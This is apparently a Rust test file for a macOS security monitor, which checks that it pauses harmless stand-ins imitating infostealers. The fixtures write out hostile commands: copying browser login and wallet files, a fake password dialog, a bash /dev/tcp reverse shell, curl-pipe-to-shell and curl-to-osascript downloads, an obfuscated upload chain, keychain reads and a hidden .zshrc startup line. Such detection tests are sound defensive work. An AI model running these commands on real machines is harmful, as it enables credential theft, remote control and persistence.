//! The real program against harmless programs that behave like thieves.
//!
//! They ask for nothing on the screen, contact nobody, and only read invented files.
mod common;
use common::{Home, Running, state};
use sha2::{Digest, Sha256};
use std::fs;
use std::io::Write;
use std::net::TcpListener;
use std::os::unix::process::CommandExt;
use std::process::{Command, Stdio};
use std::sync::mpsc::{RecvTimeoutError, channel};
use std::thread;
use std::time::{Duration, Instant};

fn is_paused(program: &Running) -> bool {
    (0..20).any(|_| {
        thread::sleep(Duration::from_millis(50));
        state(program.0.id()).starts_with('T')
    })
}

/// Not a test: what the invented programs do, which is to wait.
#[test]
#[ignore = "played by the other tests"]
fn waits() {
    thread::sleep(Duration::from_secs(30));
}

/// What the invented malware contains. Written backwards: this very file must not contain it.
fn marker() -> String {
    "REKRAM-TSET-SSELMRAH-EDNOR".chars().rev().collect()
}

/// A copy of this very file, under another name. macOS ends the copies of its own tools.
fn invented_program(home: &Home, name: &str, marker: &[u8]) -> String {
    let program = home.0.join(name);
    fs::copy(std::env::current_exe().unwrap(), &program).unwrap();
    let content = [fs::read(&program).unwrap().as_slice(), marker].concat();
    fs::write(&program, content).unwrap();
    program.to_string_lossy().into_owned()
}

fn play(program: &str, more: &[&str]) -> Running {
    Running::start(Command::new(program).args(["--exact", "waits", "--ignored"]).args(more))
}

#[test]
fn stops_what_thieves_do() {
    let home = Home::new("thief");
    let secrets = [
        "Library/Application Support/Google/Chrome/Default/Login Data",
        "Library/Application Support/Firefox/Profiles/x/key4.db",
    ];
    for secret in secrets {
        fs::create_dir_all(home.0.join(secret).parent().unwrap()).unwrap();
        fs::write(home.0.join(secret), "invented").unwrap();
    }
    let blocked = invented_program(&home, "unwanted", b"");
    let infected = invented_program(&home, "infected", marker().as_bytes());
    let miner = invented_program(&home, "helper", b"");
    let rule = format!("rule Invented {{ strings: $a = \"{}\" condition: $a }}", marker());
    fs::create_dir_all(home.0.join("data/rules")).unwrap();
    fs::write(home.0.join("data/rules/mine.yar"), rule).unwrap();
    fs::write(home.0.join("data/blocked.json"), format!("[{blocked:?}]")).unwrap();

    let watch = Running::start(&mut home.ronde(&["watch", &home.path("Documents"), "--quiet"]));
    watch.wait_for("Up to date");

    // A false password window: the words are only passed along, nothing is shown.
    let window = "display dialog \"password\" default answer \"\" with hidden answer";
    let script = Running::start(Command::new("/usr/bin/osascript").args(["-e", "delay 30", window]));
    watch.wait_for("A script asks for your password");
    assert!(is_paused(&script));

    // Two tools copy the secrets of two browsers, each gone in a few milliseconds.
    let copy = "cp \"$HOME/$1\" \"$HOME/one\"; cp \"$HOME/$2\" \"$HOME/two\"; sleep 30";
    let thief = Running::start(Command::new("/bin/sh").args(["-c", copy, "x"]).args(secrets).env("HOME", &home.0));
    watch.wait_for("reads the secrets of several apps");
    assert!(is_paused(&thief));

    let remote = "sleep 30; exit; bash -i >& /dev/tcp/203.0.113.7/4444 0>&1";
    let shell = Running::start(Command::new("/bin/bash").args(["-c", remote]));
    watch.wait_for("Someone may be controlling this Mac");
    assert!(is_paused(&shell));

    let miner = play(&miner, &["stratum+tcp://pool.example:3333"]);
    watch.wait_for("mining cryptocurrency");
    assert!(is_paused(&miner));

    let unwanted = play(&blocked, &[]);
    watch.wait_for("A program you blocked was paused");
    assert!(is_paused(&unwanted));

    let malware = play(&infected, &[]);
    watch.wait_for("Malware was paused as it started");
    assert!(is_paused(&malware));

    // Everything can continue once the owner says so, and is not accused again.
    assert!(home.ronde(&["release"]).status().unwrap().success());
    for program in [&script, &thief, &shell, &miner, &unwanted, &malware] {
        assert!(!state(program.0.id()).starts_with('T'));
    }
}

/// A list of dangerous sites that holds only this one, which belongs to nobody.
fn write_sites(home: &Home) {
    let digest = Sha256::digest("bad.example");
    fs::create_dir_all(home.0.join("data")).unwrap();
    fs::write(home.0.join("data/sites.bin"), &digest[..8]).unwrap();
}

/// Traps catch whoever opens them, and several doubtful acts of one script make an attack.
#[test]
fn traps_chains_and_sites_stop_thieves() {
    let home = Home::new("trap");
    write_sites(&home);
    let watch = Running::start(&mut home.ronde(&["watch", &home.path("Documents"), "--quiet"]));
    watch.wait_for("Up to date");
    let trap = home.0.join("Library/Application Support/Coinomi/wallets/default_wallet");
    let sent = home.0.join("sent");
    let shell = |script: &str| {
        let mut command = Command::new("/bin/sh");
        command.args(["-c", script, "x"]).args([&trap, &sent]).env("HOME", &home.0);
        Running::start(&mut command)
    };

    // It takes a wallet, then would send it away: it never gets that far.
    let start = Instant::now();
    let thief = shell("cp \"$1\" \"$2.wallet\"; touch \"$2\"; sleep 30");
    watch.wait_for("fell into a password trap");
    println!("caught after {:.0} ms", start.elapsed().as_secs_f64() * 1_000.0);
    assert!(is_paused(&thief));
    assert!(!sent.exists(), "the thief went on after the trap");

    // With its whole folder: the trap is copied without being opened. `cp` is gone within a millisecond, so a
    // busy Mac may miss one, but not all.
    let is_caught = (1..=4).any(|attempt| {
        let command = format!("cp -R \"$HOME/Library/Application Support/Coinomi\" \"$2.folder{attempt}\"; sleep 30");
        let folder = shell(&command);
        let is_heard = watch.hears("fell into a password trap", Duration::from_secs(4)).is_ok();
        println!("whole folder, attempt {attempt}: {}", if is_heard { "caught" } else { "missed" });
        is_heard && is_paused(&folder)
    });
    assert!(is_caught);

    // A script that hides what it runs, then sends a file away, to this very Mac.
    let hidden =
        "echo c2xlZXAgMzA= | base64 -D | sh & sleep 1; curl -m 1 -F f=@/etc/hosts http://127.0.0.1:9/; sleep 30";
    let chain = shell(hidden);
    watch.wait_for("Several suspicious acts in a row");
    assert!(is_paused(&chain));

    let visitor = shell("curl -m 1 -s https://cdn.bad.example/install.sh | sh; sleep 30");
    watch.wait_for("A command contacts a dangerous site");
    assert!(is_paused(&visitor));

    // A file nobody knows yet, from a site that everybody should avoid. It is reported, and stays there.
    let file = home.0.join("Documents/player.dmg");
    fs::write(home.0.join("player"), "invented").unwrap();
    let note = ["-w", "com.apple.metadata:kMDItemWhereFroms", "https://dl.bad.example/player.dmg"];
    assert!(Command::new("/usr/bin/xattr").args(note).arg(home.0.join("player")).status().unwrap().success());
    fs::rename(home.0.join("player"), &file).unwrap();
    watch.wait_for("A file comes from a dangerous site");
    assert!(file.exists());

    // The traps leave with the watch, and leave nothing behind.
    assert!(home.ronde(&["release"]).status().unwrap().success());
    let asked = Command::new("/bin/kill").args(["-TERM", &watch.0.id().to_string()]).status().unwrap();
    assert!(asked.success());
    let gone = (0..100).any(|_| {
        thread::sleep(Duration::from_millis(50));
        !home.0.join("Library/Application Support/Coinomi").exists() && !home.0.join(".electrum-ltc").exists()
    });
    assert!(gone, "a trap stayed after the watch");
}

/// A site of this very Mac that starts to answer, and never ends. Returns its address.
fn endless_site() -> String {
    let door = TcpListener::bind("127.0.0.1:0").unwrap();
    let address = format!("http://{}/script", door.local_addr().unwrap());
    thread::spawn(move || {
        let mut visitors = Vec::new();
        while let Ok((mut visitor, _)) = door.accept() {
            let _ = visitor.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 1000000\r\n\r\n-- nothing\n");
            visitors.push(visitor);
        }
    });
    address
}

/// The methods seen in 2026: scripts that never touch the disk, apps closed until the password comes, alerts
/// silenced, false wallets, and commands hidden in the settings of the Terminal.
#[test]
fn stops_the_thieves_of_2026() {
    let home = Home::new("recent");
    let watch = Running::start(&mut home.ronde(&["watch", &home.path("Documents"), "--quiet"]));
    watch.wait_for("Up to date");
    let site = endless_site();
    let shell = |script: &str, more: &[&str]| {
        let mut command = Command::new("/bin/sh");
        Running::start(command.args(["-c", script, "x"]).args(more).env("HOME", &home.0))
    };

    // Directly, then with something in between.
    for script in ["curl -s \"$1\" | osascript", "curl -s \"$1\" | tr a a | osascript -l JavaScript -"] {
        let start = Instant::now();
        let thief = shell(script, &[&site]);
        watch.wait_for("A script comes straight from the internet");
        println!("script from the internet: {:.0} ms", start.elapsed().as_secs_f64() * 1_000.0);
        assert!(is_paused(&thief));
    }

    // `-s` only says what would be done: no app of this Mac is closed.
    let start = Instant::now();
    let bully = shell("while :; do killall -s Finder Dock Terminal; sleep 0.2; done", &[]);
    watch.wait_for("A program keeps closing your apps");
    println!("lockout: {:.0} ms", start.elapsed().as_secs_f64() * 1_000.0);
    assert!(is_paused(&bully));

    // Alone it is only reported. With what it wanted to hide, it is an attack.
    let quiet =
        shell("killall -s BTMNotificationAgent; sleep 1; launchctl load /tmp/ronde-invented.plist; sleep 30", &[]);
    watch.wait_for("The alerts of macOS are being silenced");
    watch.wait_for("Several suspicious acts in a row");
    assert!(is_paused(&quiet));

    let place = home.0.join("Applications/Ledger Wallet.app/Contents/MacOS");
    fs::create_dir_all(&place).unwrap();
    let wallet =
        play(&invented_program(&home, "Applications/Ledger Wallet.app/Contents/MacOS/Ledger Wallet", b""), &[]);
    watch.wait_for("An app imitates a wallet");
    assert!(is_paused(&wallet));

    let dropped = format!("/private/tmp/ronde-test-{}", std::process::id());
    fs::copy(std::env::current_exe().unwrap(), &dropped).unwrap();
    let dropper = shell("xattr -c \"$1\"; \"$1\" --exact waits --ignored", &[&dropped]);
    watch.wait_for("A command started an anonymous program");
    drop(dropper);
    fs::remove_file(&dropped).unwrap();

    fs::write(home.0.join(".zshrc"), "export A=1\n(nohup ~/.agent >/dev/null 2>&1 &)\n").unwrap();
    watch.wait_for("A hidden command starts with your Terminal");
}

#[test]
fn counts_an_alert_that_comes_back() {
    let home = Home::new("again");
    let watch = Running::start(&mut home.ronde(&["watch", &home.path("Documents"), "--quiet"]));
    watch.wait_for("Up to date");
    // These files do not exist: nothing is added to this Mac.
    let add = |name: &str| {
        let command = format!("launchctl load /tmp/ronde-invented-{name}.plist; sleep 0.2");
        drop(Command::new("/bin/sh").args(["-c", &command]).process_group(0).stderr(Stdio::null()).status());
        watch.wait_for("A command adds something at startup")
    };
    let said = ["a", "a", "a", "b"].map(add);
    // The shell of macOS says that it is bash.
    for (line, end) in said.iter().zip([": bash", ": bash, 2 times", ": bash, 3 times", ": bash"]) {
        assert!(line.ends_with(end), "{line}");
    }
    let journal = home.ronde(&["journal"]).output().unwrap();
    assert_eq!(String::from_utf8(journal.stdout).unwrap().lines().count(), 2);
}

/// Work of every day that looks a little like theft. None of it may be paused, nor even reported.
#[test]
fn leaves_honest_work_alone() {
    let home = Home::new("honest");
    write_sites(&home);
    let watch = Running::start(&mut home.ronde(&["watch", &home.path("Documents"), "--quiet"]));
    watch.wait_for("Up to date");
    let work = [
        // Looks for a word everywhere, measures folders, saves everything.
        "grep -rs invoice \"$HOME/Library\" \"$HOME/.electrum-ltc\"",
        "find \"$HOME\" -type f; du -sh \"$HOME/Library\"; ls -lR \"$HOME/Library\"",
        "mkdir -p \"$HOME/save\"; rsync -a \"$HOME/Library\" \"$HOME/save/\"",
        "tar -cf \"$HOME/save.tar\" -C \"$HOME\" Library Documents",
        // Reads a picture sent as text, asks a server of this Mac, unlocks an app that was just built.
        "echo aGVsbG8= | base64 -D > \"$HOME/picture\"; curl -m 1 -s http://127.0.0.1:9/health",
        "touch \"$HOME/built\"; xattr -c \"$HOME/built\"; launchctl list > /dev/null; crontab -l",
        "sh \"$HOME/build.sh\"; echo 'echo built' | sh",
        // Asks a server, and runs a script of its own beside it. Installs a tool the usual way.
        "curl -m 1 -s http://127.0.0.1:9/a > \"$HOME/answer\"; echo 'return 1' | osascript",
        "curl -m 1 -s http://127.0.0.1:9/install.sh | sh; osascript -e 'return 1'",
        "osascript <<'END'\nreturn 1\nEND",
        // Decodes something and runs something else, side by side.
        "echo aGVsbG8= | base64 -d; echo true | sh; echo aGVsbG8= | base64 -d | cat | shasum",
        // The end of a script that sets macOS up.
        "killall -s Dock Finder Safari SystemUIServer NotificationCenter; killall -s Dock",
        "echo 'eval \"$(/opt/homebrew/bin/brew shellenv)\"' >> \"$HOME/.zshrc\"; sleep 6",
    ];
    fs::write(home.0.join("build.sh"), "echo building\n").unwrap();
    for script in work {
        let mut done = Running::start(Command::new("/bin/sh").args(["-c", script]).env("HOME", &home.0));
        let end = Instant::now() + Duration::from_secs(20);
        while done.0.try_wait().unwrap().is_none() {
            assert!(Instant::now() < end, "still held after 20 s: {script}");
            thread::sleep(Duration::from_millis(20));
        }
    }
    thread::sleep(Duration::from_secs(1));
    let said: Vec<String> = watch.1.try_iter().collect();
    assert!(said.is_empty(), "{said:#?}");
}

/// Programs that live a few milliseconds are the hardest to see.
#[test]
fn sees_programs_that_last_an_instant() {
    const TRIES: usize = 40;
    let home = Home::new("brief");
    let watch = Running::start(&mut home.ronde(&["watch", &home.path("Documents"), "--quiet", "--no-pause"]));
    watch.wait_for("Up to date");
    for _ in 0..TRIES {
        // An entry that does not exist: macOS answers at once, and asks nothing.
        let command = ["find-generic-password", "-wa", "Ronde Invented Safe Storage"];
        let mut tool = Command::new("/usr/bin/security");
        tool.args(command).process_group(0).stdout(Stdio::null()).stderr(Stdio::null()).status().unwrap();
    }
    thread::sleep(Duration::from_secs(1));
    let seen = watch.1.try_iter().filter(|line| line.contains("reads passwords in your keychain")).count();
    println!("{seen} of {TRIES} programs seen");
    assert!(seen * 10 >= TRIES * 9, "only {seen} of {TRIES} seen");
}

/// A program that writes all the time, such as one that keeps a journal, must not hide what arrives beside it.
#[test]
fn catches_a_file_that_arrives_beside_a_busy_one() {
    let home = Home::new("busy");
    let folder = home.0.join("Downloads");
    fs::create_dir_all(&folder).unwrap();
    let rule = format!("rule Invented {{ strings: $a = \"{}\" condition: $a }}", marker());
    fs::create_dir_all(home.0.join("data/rules")).unwrap();
    fs::write(home.0.join("data/rules/mine.yar"), rule).unwrap();
    let watch = Running::start(&mut home.ronde(&["watch", folder.to_str().unwrap(), "--quiet"]));
    watch.wait_for("Up to date");
    let (stop, stopped) = channel::<()>();
    let journal = folder.join("journal.txt");
    let writer = thread::spawn(move || {
        while stopped.recv_timeout(Duration::from_millis(50)) == Err(RecvTimeoutError::Timeout) {
            fs::write(&journal, "still writing").unwrap();
        }
    });
    thread::sleep(Duration::from_secs(1));
    let file = folder.join("invoice.txt");
    fs::write(&file, marker()).unwrap();
    let start = Instant::now();
    while file.exists() && start.elapsed() < Duration::from_secs(4) {
        thread::sleep(Duration::from_millis(50));
    }
    let took = start.elapsed();
    drop(stop);
    writer.join().unwrap();
    println!("in quarantine after {:.1} s", took.as_secs_f64());
    assert!(!file.exists(), "still there after {took:?}");
}
